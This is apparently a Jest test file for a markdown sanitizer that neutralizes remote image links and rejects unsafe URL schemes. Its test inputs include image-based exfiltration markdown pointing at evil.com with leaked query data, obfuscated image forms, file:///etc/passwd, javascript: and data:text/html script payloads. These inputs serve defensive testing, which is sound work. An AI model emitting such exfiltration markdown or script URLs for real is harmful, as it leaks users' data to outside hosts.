import {
  isSafeExternalUrl,
  stripRemoteMarkdownImages,
} from '../sanitizeMarkdown';

describe('stripRemoteMarkdownImages', () => {
  it('leaves plain text and ordinary links unchanged', () => {
    const md = 'Hello [PocketPal](https://example.com) and ![not-a-ref]!';
    expect(stripRemoteMarkdownImages(md)).toBe(md);
  });

  it('neutralizes inline remote http and https images into links', () => {
    expect(
      stripRemoteMarkdownImages('Look ![secret](https://evil.com/leak?q=1)'),
    ).toBe('Look [secret](https://evil.com/leak?q=1)');
    expect(
      stripRemoteMarkdownImages('![](http://evil.com/pixel.gif "tracker")'),
    ).toBe('[](http://evil.com/pixel.gif "tracker")');
  });

  it('neutralizes protocol-relative, angle-bracketed, and obfuscated image URLs', () => {
    expect(stripRemoteMarkdownImages('![x](//evil.com/track.png)')).toBe(
      '[x](//evil.com/track.png)',
    );
    expect(stripRemoteMarkdownImages('![x](<https://evil.com/a b.png>)')).toBe(
      '[x](<https://evil.com/a b.png>)',
    );
    expect(stripRemoteMarkdownImages('![x](&#104;ttps://evil.com/leak)')).toBe(
      '[x](&#104;ttps://evil.com/leak)',
    );
    expect(
      stripRemoteMarkdownImages(
        '![x](https://en.wikipedia.org/wiki/A_(b).png)',
      ),
    ).toBe('[x](https://en.wikipedia.org/wiki/A_(b).png)');
  });

  it('does not leave an active image syntax when preceded by extra exclamation marks', () => {
    expect(stripRemoteMarkdownImages('!![x](https://evil.com/leak)')).toBe(
      '\\![x](https://evil.com/leak)',
    );
    expect(stripRemoteMarkdownImages('!!![x](https://evil.com/leak)')).toBe(
      '!\\![x](https://evil.com/leak)',
    );
  });

  it('neutralizes nested remote images inside alt text or links', () => {
    expect(
      stripRemoteMarkdownImages(
        '[![leak](https://evil.com/a.png)](https://example.com)',
      ),
    ).toBe('[[leak](https://evil.com/a.png)](https://example.com)');
    expect(
      stripRemoteMarkdownImages(
        '![![inner](https://evil.com/1)](https://evil.com/2)',
      ),
    ).toBe('[[inner](https://evil.com/1)](https://evil.com/2)');
  });

  it('neutralizes full, collapsed, and shortcut reference-style remote images', () => {
    const md = [
      'Full: ![a][img]',
      'Collapsed: ![img][]',
      'Shortcut: ![img]',
      '',
      '[img]: https://evil.com/leak?data=secret',
    ].join('\n');

    expect(stripRemoteMarkdownImages(md)).toBe(
      [
        'Full: [a][img]',
        'Collapsed: [img][]',
        'Shortcut: [img]',
        '',
        '[img]: https://evil.com/leak?data=secret',
      ].join('\n'),
    );
  });

  it('allows inline raster data:image URIs', () => {
    const inlineImg = '![ok](data:image/png;base64,iVBORw0KGgo=)';
    expect(stripRemoteMarkdownImages(inlineImg)).toBe(inlineImg);
  });

  it('blocks data:image/svg+xml and file: image URIs', () => {
    expect(stripRemoteMarkdownImages('![svg](data:image/svg+xml,<svg/>)')).toBe(
      '[svg](data:image/svg+xml,<svg/>)',
    );
    expect(stripRemoteMarkdownImages('![local](file:///etc/passwd)')).toBe(
      '[local](file:///etc/passwd)',
    );
  });

  it('does not modify image syntax inside inline code spans or fenced code blocks', () => {
    const md = [
      'Inline `![code](https://evil.com/1.png)` and ``![code2](https://evil.com/2.png)``.',
      '',
      '```markdown',
      '![fenced](https://evil.com/3.png)',
      '```',
      '',
      'Outside ![live](https://evil.com/4.png)',
    ].join('\n');

    expect(stripRemoteMarkdownImages(md)).toBe(
      [
        'Inline `![code](https://evil.com/1.png)` and ``![code2](https://evil.com/2.png)``.',
        '',
        '```markdown',
        '![fenced](https://evil.com/3.png)',
        '```',
        '',
        'Outside [live](https://evil.com/4.png)',
      ].join('\n'),
    );
  });
});

describe('isSafeExternalUrl', () => {
  it.each([
    'https://example.com/path?a=1',
    'http://example.com',
    'HTTPS://EXAMPLE.COM',
    'mailto:user@example.com',
    '  https://example.com  ',
  ])('allows safe URL %s', url => {
    expect(isSafeExternalUrl(url)).toBe(true);
  });

  it.each([
    '',
    '   ',
    'javascript' + ':alert(1)',
    'file:///etc/passwd',
    'tel:+1234567890',
    'sms:+1234567890',
    'intent://scan/#Intent;end',
    'pocketpal://app',
    'data:text/html,<script>alert(1)</script>',
    'https://example.com\nEvil',
  ])('rejects unsafe URL %j', url => {
    expect(isSafeExternalUrl(url)).toBe(false);
  });
});
